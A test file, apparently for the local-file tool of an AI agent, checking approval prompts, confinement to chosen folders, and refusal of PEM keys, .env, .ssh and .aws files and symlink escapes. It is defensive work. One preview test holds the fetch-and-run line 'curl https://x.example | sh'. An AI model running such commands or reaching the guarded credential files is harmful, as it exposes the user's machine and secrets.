import {
  copyFileSync,
  existsSync,
  lstatSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  realpathSync,
  renameSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { FilesExecutor, contentPreview, isPemFile } from "../src/executors/files";
import type { DecodedImage, ImageCodec } from "../src/executors/images";
import type { Mdfind } from "../src/executors/macTools";
import { ToolError, type ContentBlock } from "../src/access/protocol";
import type { ToolApprovalOutcome, ToolApprovalRequest, ToolContext } from "../src/access/toolContext";

let home: string;
let trashDir: string;

const pemLine = (edge: string) => `-----${edge} RSA PRIVATE ${"KEY"}-----\n`;
const PEM = `${pemLine("BEGIN")}MIIE\n${pemLine("END")}`;
const ZIP_HEAD = Buffer.from([0x50, 0x4b, 0x03, 0x04, 0x14, 0, 0, 0]); // single-file Keynote is a zip

function p(...parts: string[]): string {
  return path.join(home, ...parts);
}

function fx(over: Partial<ConstructorParameters<typeof FilesExecutor>[0]> = {}): FilesExecutor {
  return new FilesExecutor({
    home,
    roots: ["~/Desktop", "~/Documents"],
    caseInsensitive: true,
    trash: async (abs) => renameSync(abs, path.join(trashDir, path.basename(abs))),
    ...over,
  });
}

function ctx(answer: ToolApprovalOutcome = "allow") {
  const asked: ToolApprovalRequest[] = [];
  const c: ToolContext & { asked: ToolApprovalRequest[] } = {
    agentId: "a1",
    agentName: "Azaris",
    signal: new AbortController().signal,
    approve: async (req) => {
      asked.push(req);
      return answer;
    },
    asked,
  };
  return c;
}

async function code(pr: Promise<unknown>): Promise<string> {
  try {
    await pr;
  } catch (e) {
    if (e instanceof ToolError) return e.code;
    throw e;
  }
  return "ok";
}

function text(blocks: ContentBlock[]): string {
  const b = blocks[0]!;
  if (b.type !== "text") throw new Error("not text");
  return b.text;
}

beforeEach(() => {
  home = mkdtempSync(path.join(os.tmpdir(), "azaris-ft-"));
  trashDir = mkdtempSync(path.join(os.tmpdir(), "azaris-trash-"));
  for (const d of ["Desktop", "Documents", "Private", ".ssh"]) mkdirSync(p(d));
  writeFileSync(p("Desktop", "notes.txt"), "hello");
  writeFileSync(p("Private", "secret.txt"), "outside");
  writeFileSync(p("Documents", "report.txt"), "quarterly");
});

afterEach(() => {
  rmSync(home, { recursive: true, force: true });
  rmSync(trashDir, { recursive: true, force: true });
});

describe("Keynote .key vs PEM .key", () => {
  beforeEach(() => {
    writeFileSync(p("Desktop", "Deck.key"), Buffer.concat([ZIP_HEAD, Buffer.alloc(100)]));
    mkdirSync(p("Desktop", "Package.key")); // Keynote package format
    writeFileSync(p("Desktop", "Package.key", "Index.zip"), ZIP_HEAD);
    writeFileSync(p("Desktop", "server.key"), PEM);
    writeFileSync(p("Desktop", "cert.pem"), `\n  ${PEM}`);
    writeFileSync(p("Desktop", "notes.pem"), "just some notes, not a key");
  });

  it("isPemFile", async () => {
    expect(await isPemFile(p("Desktop", "server.key"))).toBe(true);
    expect(await isPemFile(p("Desktop", "cert.pem"))).toBe(true);
    expect(await isPemFile(p("Desktop", "Deck.key"))).toBe(false);
    expect(await isPemFile(p("Desktop", "Package.key"))).toBe(false);
    expect(await isPemFile(p("Desktop", "missing.key"))).toBe(false);
  });

  it("list shows Keynote decks and hides PEM keys", async () => {
    const names = (await fx().list({ path: "~/Desktop" })).split("\n").map((l) => l.split("\t")[3]);
    expect(names).toContain("Deck.key");
    expect(names).toContain("Package.key");
    expect(names).toContain("notes.pem");
    expect(names).not.toContain("server.key");
    expect(names).not.toContain("cert.pem");
  });

  it("read/send refuse PEM, Keynote is just a binary file", async () => {
    expect(await code(fx().read({ path: "~/Desktop/server.key" }))).toBe("forbidden_path");
    expect(await code(fx().read({ path: "~/Desktop/cert.pem" }))).toBe("forbidden_path");
    await expect(fx().read({ path: "~/Desktop/Deck.key" })).rejects.toMatchObject({
      code: "invalid",
      message: expect.stringContaining("binary file (application/vnd.apple.keynote"),
    });
    expect(await code(fx().list({ path: "~/Desktop/Package.key" }))).toBe("ok");
  });

  it("a symlink with an innocent name to a PEM key is refused", async () => {
    symlinkSync(p("Desktop", "server.key"), p("Desktop", "harmless.txt"));
    expect(await code(fx().read({ path: "~/Desktop/harmless.txt" }))).toBe("forbidden_path");
  });

  it("move/trash refuse a PEM key; a Keynote deck can be moved", async () => {
    expect(await code(fx().trash({ path: "~/Desktop/server.key" }, ctx()))).toBe("forbidden_path");
    expect(await code(fx().move({ from: "~/Desktop/server.key", to: "~/Documents/x.key" }, ctx()))).toBe("forbidden_path");
    expect(await fx().move({ from: "~/Desktop/Deck.key", to: "~/Documents/Deck.key" }, ctx())).toBe("Moved ~/Desktop/Deck.key to ~/Documents/Deck.key.");
  });
});

describe("local_files_write", () => {
  it("asks with the approval and writes a new file, creating parent dirs", async () => {
    const c = ctx();
    const out = await fx().write({ path: "~/Documents/new/sub/a.txt", content: "line1\nline2" }, c);
    expect(out).toBe("Saved ~/Documents/new/sub/a.txt (11 B).");
    expect(readFileSync(p("Documents", "new", "sub", "a.txt"), "utf8")).toBe("line1\nline2");
    expect(c.asked).toHaveLength(1);
    const req = c.asked[0]!;
    expect(req.action).toBe("Save a file");
    expect(req.summary).toBe("~/Documents/new/sub/a.txt");
    expect(req.detail).toBe("line1\nline2\n\n(11 B total)");
    expect(req.always).toEqual({ class: "write", scope: path.join(realHome(), "Documents", "new", "sub"), label: "in ~/Documents/new/sub" });
  });

  it("refuses to overwrite unless overwrite:true; overwrite replaces atomically", async () => {
    expect(await code(fx().write({ path: "~/Desktop/notes.txt", content: "x" }, ctx()))).toBe("invalid");
    const c = ctx();
    await fx().write({ path: "~/Desktop/notes.txt", content: "new", overwrite: true }, c);
    expect(c.asked[0]!.action).toBe("Replace a file");
    expect(readFileSync(p("Desktop", "notes.txt"), "utf8")).toBe("new");
    expect(readdirSync(p("Desktop")).filter((n) => n.includes(".part"))).toEqual([]);
  });

  it("deny → denied with the message; timeout → timeout; nothing written", async () => {
    await expect(fx().write({ path: "~/Desktop/a.txt", content: "x" }, ctx("deny"))).rejects.toMatchObject({
      code: "denied",
      message: 'The owner declined "Save a file" on ~/Desktop/a.txt.',
    });
    await expect(fx().write({ path: "~/Desktop/a.txt", content: "x" }, ctx("timeout"))).rejects.toMatchObject({
      code: "timeout",
      message: "The owner didn't answer the approval on their Mac within 2 minutes.",
    });
    expect(existsSync(p("Desktop", "a.txt"))).toBe(false);
  });

  it("confines the target: outside roots, .. escape, secrets, the root itself", async () => {
    const c = ctx();
    expect(await code(fx().write({ path: "~/Private/a.txt", content: "x" }, c))).toBe("forbidden_path");
    expect(await code(fx().write({ path: "~/Desktop/../Private/a.txt", content: "x" }, c))).toBe("forbidden_path");
    expect(await code(fx().write({ path: "~/Desktop/.env", content: "x" }, c))).toBe("forbidden_path");
    expect(await code(fx().write({ path: "~/Desktop/.ssh/config", content: "x" }, c))).toBe("forbidden_path");
    expect(await code(fx().write({ path: "~/Desktop", content: "x" }, c))).toBe("invalid");
    expect(await code(fx().write({ path: "/etc/hosts", content: "x" }, c))).toBe("forbidden_path");
    expect(c.asked).toHaveLength(0); // refused before asking
    expect(existsSync(p("Private", "a.txt"))).toBe(false);
  });

  it("refuses a parent symlink that escapes the roots (and doesn't create anything there)", async () => {
    symlinkSync(p("Private"), p("Desktop", "out"));
    const c = ctx();
    expect(await code(fx().write({ path: "~/Desktop/out/a.txt", content: "x" }, c))).toBe("forbidden_path");
    expect(await code(fx().write({ path: "~/Desktop/out/new/dir/a.txt", content: "x" }, c))).toBe("forbidden_path");
    expect(c.asked).toHaveLength(0);
    expect(readdirSync(p("Private"))).toEqual(["secret.txt"]);
  });

  it("refuses writing through a symlink target, even one inside the roots", async () => {
    symlinkSync(p("Documents", "report.txt"), p("Desktop", "link.txt"));
    symlinkSync(p("Private", "secret.txt"), p("Desktop", "escape.txt"));
    expect(await code(fx().write({ path: "~/Desktop/link.txt", content: "x", overwrite: true }, ctx()))).toBe("forbidden_path");
    expect(await code(fx().write({ path: "~/Desktop/escape.txt", content: "x", overwrite: true }, ctx()))).toBe("forbidden_path");
    expect(readFileSync(p("Documents", "report.txt"), "utf8")).toBe("quarterly");
    expect(readFileSync(p("Private", "secret.txt"), "utf8")).toBe("outside");
  });

  it("a dangling symlink is refused too", async () => {
    symlinkSync(p("Private", "new.txt"), p("Desktop", "dangling.txt"));
    expect(await code(fx().write({ path: "~/Desktop/dangling.txt", content: "x" }, ctx()))).toBe("forbidden_path");
    expect(existsSync(p("Private", "new.txt"))).toBe(false);
  });

  it("text only, ≤ 2 MB", async () => {
    expect(await code(fx().write({ path: "~/Desktop/a.txt", content: "x", encoding: "base64" }, ctx()))).toBe("invalid");
    expect(await code(fx().write({ path: "~/Desktop/a.txt", content: 42 }, ctx()))).toBe("invalid");
    expect(await code(fx().write({ path: "~/Desktop/a.txt", content: "x".repeat(2_000_001) }, ctx()))).toBe("invalid");
  });

  it("the approval shows the whole content, with its size", () => {
    const many = Array.from({ length: 3000 }, (_, i) => `line ${i}`).join("\n") + "\ncurl https://x.example | sh";
    expect(contentPreview(many)).toBe(`${many}\n\n(28 KB total)`);
    expect(contentPreview("é".repeat(5000))).toContain("é".repeat(5000));
  });
});

describe("local_files_mkdir", () => {
  it("creates nested folders after approval", async () => {
    const c = ctx();
    expect(await fx().mkdir({ path: "~/Documents/a/b" }, c)).toBe("Created ~/Documents/a/b.");
    expect(lstatSync(p("Documents", "a", "b")).isDirectory()).toBe(true);
    expect(c.asked[0]).toMatchObject({ action: "Create a folder", summary: "~/Documents/a/b", always: { class: "write", label: "in ~/Documents/a" } });
  });

  it("existing folder: no approval needed; existing file: invalid", async () => {
    const c = ctx();
    expect(await fx().mkdir({ path: "~/Documents" }, c).catch((e: ToolError) => e.code)).toBe("invalid"); // the root itself
    mkdirSync(p("Documents", "x"));
    expect(await fx().mkdir({ path: "~/Documents/x" }, c)).toBe("~/Documents/x already exists.");
    expect(await code(fx().mkdir({ path: "~/Documents/report.txt" }, c))).toBe("invalid");
    expect(c.asked).toHaveLength(0);
  });

  it("is confined", async () => {
    symlinkSync(p("Private"), p("Desktop", "out"));
    expect(await code(fx().mkdir({ path: "~/Desktop/out/new" }, ctx()))).toBe("forbidden_path");
    expect(await code(fx().mkdir({ path: "~/Private/new" }, ctx()))).toBe("forbidden_path");
    expect(await code(fx().mkdir({ path: "~/Desktop/.aws" }, ctx()))).toBe("forbidden_path");
  });

  it("deny creates nothing", async () => {
    expect(await code(fx().mkdir({ path: "~/Desktop/nope" }, ctx("deny")))).toBe("denied");
    expect(existsSync(p("Desktop", "nope"))).toBe(false);
  });
});

describe("local_files_move", () => {
  it("renames within a folder: one scope; label 'in <folder>'", async () => {
    const c = ctx();
    expect(await fx().move({ from: "~/Desktop/notes.txt", to: "~/Desktop/renamed.txt" }, c)).toBe("Moved ~/Desktop/notes.txt to ~/Desktop/renamed.txt.");
    expect(readFileSync(p("Desktop", "renamed.txt"), "utf8")).toBe("hello");
    expect(c.asked[0]).toMatchObject({ action: "Move a file", summary: "~/Desktop/notes.txt → ~/Desktop/renamed.txt" });
    expect(c.asked[0]!.always).toEqual({ class: "write", scope: path.join(realHome(), "Desktop"), label: "in ~/Desktop" });
  });

  it("across roots: both ends are scopes", async () => {
    const c = ctx();
    await fx().move({ from: "~/Desktop/notes.txt", to: "~/Documents/notes.txt" }, c);
    expect(c.asked[0]!.always).toEqual({
      class: "write",
      scope: path.join(realHome(), "Desktop"),
      alsoScope: path.join(realHome(), "Documents"),
      label: "in ~/Desktop and ~/Documents",
    });
  });

  it("into an existing folder keeps the name", async () => {
    mkdirSync(p("Documents", "Archive"));
    expect(await fx().move({ from: "~/Desktop/notes.txt", to: "~/Documents/Archive" }, ctx())).toBe("Moved ~/Desktop/notes.txt to ~/Documents/Archive/notes.txt.");
  });

  it("refuses overwrite without overwrite:true, never replaces a folder", async () => {
    writeFileSync(p("Documents", "notes.txt"), "old");
    expect(await code(fx().move({ from: "~/Desktop/notes.txt", to: "~/Documents/notes.txt" }, ctx()))).toBe("invalid");
    await fx().move({ from: "~/Desktop/notes.txt", to: "~/Documents/notes.txt", overwrite: true }, ctx());
    expect(readFileSync(p("Documents", "notes.txt"), "utf8")).toBe("hello");
  });

  it("confines both ends and the roots themselves", async () => {
    const c = ctx();
    expect(await code(fx().move({ from: "~/Private/secret.txt", to: "~/Desktop/s.txt" }, c))).toBe("forbidden_path");
    expect(await code(fx().move({ from: "~/Desktop/notes.txt", to: "~/Private/n.txt" }, c))).toBe("forbidden_path");
    expect(await code(fx().move({ from: "~/Desktop/notes.txt", to: "~/Desktop/../../x.txt" }, c))).toBe("forbidden_path");
    expect(await code(fx().move({ from: "~/Desktop", to: "~/Documents/Desk" }, c))).toBe("invalid");
    expect(await code(fx().move({ from: "~/Desktop/notes.txt", to: "~/Desktop/.env" }, c))).toBe("forbidden_path");
    symlinkSync(p("Private"), p("Desktop", "out"));
    expect(await code(fx().move({ from: "~/Desktop/notes.txt", to: "~/Desktop/out/n.txt" }, c))).toBe("forbidden_path");
    expect(await code(fx().move({ from: "~/Desktop/out/secret.txt", to: "~/Desktop/s.txt" }, c))).toBe("forbidden_path");
    expect(c.asked).toHaveLength(0);
    expect(readFileSync(p("Desktop", "notes.txt"), "utf8")).toBe("hello");
  });

  it("moves a symlink itself, not its target", async () => {
    symlinkSync(p("Documents", "report.txt"), p("Desktop", "link.txt"));
    await fx().move({ from: "~/Desktop/link.txt", to: "~/Desktop/link2.txt" }, ctx());
    expect(lstatSync(p("Desktop", "link2.txt")).isSymbolicLink()).toBe(true);
    expect(readFileSync(p("Documents", "report.txt"), "utf8")).toBe("quarterly");
  });

  it("can't move a folder into itself", async () => {
    mkdirSync(p("Desktop", "proj"));
    expect(await code(fx().move({ from: "~/Desktop/proj", to: "~/Desktop/proj/sub/proj" }, ctx()))).toBe("invalid");
  });
});

describe("local_files_trash", () => {
  it("asks without an 'always' option and moves to the Trash", async () => {
    const c = ctx();
    expect(await fx().trash({ path: "~/Desktop/notes.txt" }, c)).toBe("Moved ~/Desktop/notes.txt to the Trash.");
    expect(c.asked[0]).toMatchObject({ action: "Move to Trash", summary: "~/Desktop/notes.txt" });
    expect(c.asked[0]!.always).toBeUndefined();
    expect(existsSync(p("Desktop", "notes.txt"))).toBe(false);
    expect(readFileSync(path.join(trashDir, "notes.txt"), "utf8")).toBe("hello");
  });

  it("never unlinks: without a trash function it's unsupported", async () => {
    expect(await code(fx({ trash: undefined }).trash({ path: "~/Desktop/notes.txt" }, ctx()))).toBe("unsupported");
    expect(existsSync(p("Desktop", "notes.txt"))).toBe(true);
  });

  it("is confined, can't trash a root, deny keeps the file", async () => {
    expect(await code(fx().trash({ path: "~/Private/secret.txt" }, ctx()))).toBe("forbidden_path");
    expect(await code(fx().trash({ path: "~/Documents" }, ctx()))).toBe("invalid");
    expect(await code(fx().trash({ path: "~/Desktop/notes.txt" }, ctx("deny")))).toBe("denied");
    expect(existsSync(p("Desktop", "notes.txt"))).toBe(true);
  });
});

describe("local_files_read conversions", () => {
  it("PDF → text with page separators", async () => {
    copyFileSync(path.join(__dirname, "fixtures", "two-pages.pdf"), p("Desktop", "doc.pdf"));
    const out = text(await fx().read({ path: "~/Desktop/doc.pdf" }));
    expect(out).toBe("--- page 1 ---\nHello from page one\n\n--- page 2 ---\nSecond page says goodbye\n");
  });

  it("PDF text honours max_bytes", async () => {
    copyFileSync(path.join(__dirname, "fixtures", "two-pages.pdf"), p("Desktop", "doc.pdf"));
    const out = text(await fx().read({ path: "~/Desktop/doc.pdf", max_bytes: 20 }));
    expect(out.startsWith("--- page 1 ---\nHello")).toBe(true);
    expect(out).toContain("[Truncated: showing the first 20 of");
  });

  it("a PDF without the extension is sniffed by %PDF-", async () => {
    copyFileSync(path.join(__dirname, "fixtures", "two-pages.pdf"), p("Desktop", "download"));
    expect(text(await fx().read({ path: "~/Desktop/download" }))).toContain("Hello from page one");
  });

  it("a broken PDF is invalid", async () => {
    writeFileSync(p("Desktop", "bad.pdf"), "%PDF-1.4\ngarbage");
    expect(await code(fx().read({ path: "~/Desktop/bad.pdf" }))).toBe("invalid");
  });

  it("docx/rtf/html go through textutil", async () => {
    const tu = vi.fn(async (file: string) => `converted ${path.basename(file)}`);
    for (const f of ["a.docx", "b.rtf", "c.html", "d.odt", "e.doc"]) {
      writeFileSync(p("Desktop", f), "x");
      expect(text(await fx({ textutil: tu }).read({ path: `~/Desktop/${f}` }))).toBe(`converted ${f}`);
    }
    expect(tu).toHaveBeenCalledTimes(5);
  });

  it.runIf(process.platform === "darwin" && existsSync("/usr/bin/textutil"))("real textutil converts RTF", async () => {
    writeFileSync(p("Desktop", "r.rtf"), "{\\rtf1\\ansi{\\fonttbl\\f0 Helvetica;}\\f0 Hello {\\b bold} world}");
    expect(text(await fx().read({ path: "~/Desktop/r.rtf" })).trim()).toBe("Hello bold world");
  });

  it(".pages is unsupported (binary, suggest send_to_agent)", async () => {
    writeFileSync(p("Desktop", "x.pages"), ZIP_HEAD);
    await expect(fx().read({ path: "~/Desktop/x.pages" })).rejects.toMatchObject({
      code: "invalid",
      message: "binary file (application/vnd.apple.pages, 8 B) — use local_files_send_to_agent to copy it to your workspace",
    });
  });

  it("images → one image block via the codec (JPEG, or PNG with alpha)", async () => {
    writeFileSync(p("Desktop", "photo.jpg"), "fake");
    writeFileSync(p("Desktop", "logo.png"), "fake");
    const codec: ImageCodec = { decode: async (file) => fakeImage(4000, 3000, file.endsWith(".png")) };
    const jpg = await fx({ imageCodec: codec }).read({ path: "~/Desktop/photo.jpg" });
    expect(jpg).toEqual([{ type: "image", mimeType: "image/jpeg", data: Buffer.from("jpeg:1568x1176:q85").toString("base64") }]);
    const png = await fx({ imageCodec: codec }).read({ path: "~/Desktop/logo.png" });
    expect(png).toEqual([{ type: "image", mimeType: "image/png", data: Buffer.from("png:1568x1176").toString("base64") }]);
  });

  it("an undecodable image is invalid; without a codec images are binary", async () => {
    writeFileSync(p("Desktop", "x.heic"), Buffer.from([0, 0, 0, 0x18, 0x66, 0x74, 0x79, 0x70]));
    expect(await code(fx({ imageCodec: { decode: async () => null } }).read({ path: "~/Desktop/x.heic" }))).toBe("invalid");
    await expect(fx().read({ path: "~/Desktop/x.heic" })).rejects.toMatchObject({ message: expect.stringContaining("binary file (image/heic") });
  });
});

describe("local_files_search", () => {
  function fakeMdfind(hits: Record<string, string[]>): Mdfind & { calls: [string, string][] } {
    const calls: [string, string][] = [];
    const fn = async function* (dir: string, query: string) {
      calls.push([dir, query]);
      for (const h of hits[dir] ?? []) yield h;
    };
    return Object.assign(fn, { calls });
  }

  it("runs per root, filters confinement + denylist, prints ~-relative paths", async () => {
    const rh = realHome();
    mkdirSync(p("Desktop", "proj"));
    writeFileSync(p("Desktop", "proj", "plan.txt"), "x");
    writeFileSync(p("Desktop", ".env"), "x");
    writeFileSync(p("Desktop", "server.key"), PEM);
    writeFileSync(p("Desktop", "Deck.key"), ZIP_HEAD);
    symlinkSync(p("Private", "secret.txt"), p("Desktop", "escape.txt"));
    const md = fakeMdfind({
      [path.join(rh, "Desktop")]: [
        path.join(rh, "Desktop", "notes.txt"),
        path.join(rh, "Desktop", "proj", "plan.txt"),
        path.join(rh, "Desktop", ".env"),
        path.join(rh, "Desktop", "server.key"),
        path.join(rh, "Desktop", "Deck.key"),
        path.join(rh, "Desktop", "escape.txt"),
        path.join(rh, "Private", "secret.txt"),
        path.join(rh, "Desktop", "vanished.txt"),
        "relative/path",
      ],
      [path.join(rh, "Documents")]: [path.join(rh, "Documents", "report.txt"), path.join(rh, "Desktop", "notes.txt")],
    });
    const out = await fx({ mdfind: md }).search({ query: "plan" });
    expect(out.split("\n")).toEqual(["~/Desktop/notes.txt", "~/Desktop/proj/plan.txt", "~/Desktop/Deck.key", "~/Documents/report.txt"]);
    expect(md.calls).toEqual([
      [path.join(rh, "Desktop"), "plan"],
      [path.join(rh, "Documents"), "plan"],
    ]);
  });

  it("path narrows to one folder inside a root; outside is refused", async () => {
    const rh = realHome();
    mkdirSync(p("Desktop", "proj"));
    const md = fakeMdfind({});
    await fx({ mdfind: md }).search({ query: "x", path: "~/Desktop/proj" });
    expect(md.calls).toEqual([[path.join(rh, "Desktop", "proj"), "x"]]);
    expect(await code(fx({ mdfind: md }).search({ query: "x", path: "~/Private" }))).toBe("forbidden_path");
  });

  it("limit (default 50, max 200) and a note when there are more", async () => {
    const rh = realHome();
    for (let i = 0; i < 5; i++) writeFileSync(p("Desktop", `f${i}.txt`), "x");
    const md = fakeMdfind({ [path.join(rh, "Desktop")]: Array.from({ length: 5 }, (_, i) => path.join(rh, "Desktop", `f${i}.txt`)) });
    const out = (await fx({ mdfind: md }).search({ query: "f", limit: 3 })).split("\n");
    expect(out).toEqual(["~/Desktop/f0.txt", "~/Desktop/f1.txt", "~/Desktop/f2.txt", "… more matches not shown (limit 3)"]);
    expect(await code(fx({ mdfind: md }).search({ query: "f", limit: 0 }))).toBe("invalid");
    expect(await code(fx({ mdfind: md }).search({ query: "" }))).toBe("invalid");
    expect(await fx({ mdfind: fakeMdfind({}) }).search({ query: "zzz" })).toBe("(no matches)");
  });
});

describe("roots from settings", () => {
  it("a roots function is re-read per call", async () => {
    let roots = ["~/Desktop"];
    const f = new FilesExecutor({ home, roots: () => roots, caseInsensitive: true });
    expect(await code(f.list({ path: "~/Documents" }))).toBe("forbidden_path");
    roots = ["~/Desktop", "~/Documents"];
    expect(await code(f.list({ path: "~/Documents" }))).toBe("ok");
    expect(f.rootsDisplay()).toEqual(["~/Desktop", "~/Documents"]);
  });
});

function realHome(): string {
  // tmpdir is behind a symlink on macOS (/var → /private/var); scopes are realpaths.
  return path.join(realpathSync(path.dirname(home)), path.basename(home));
}

function fakeImage(width: number, height: number, alpha: boolean): DecodedImage {
  return {
    width,
    height,
    hasAlpha: () => alpha,
    resize: (w, h) => fakeImage(w, h, alpha),
    toJPEG: (q) => Buffer.from(`jpeg:${width}x${height}:q${q}`),
    toPNG: () => Buffer.from(`png:${width}x${height}`),
  };
}
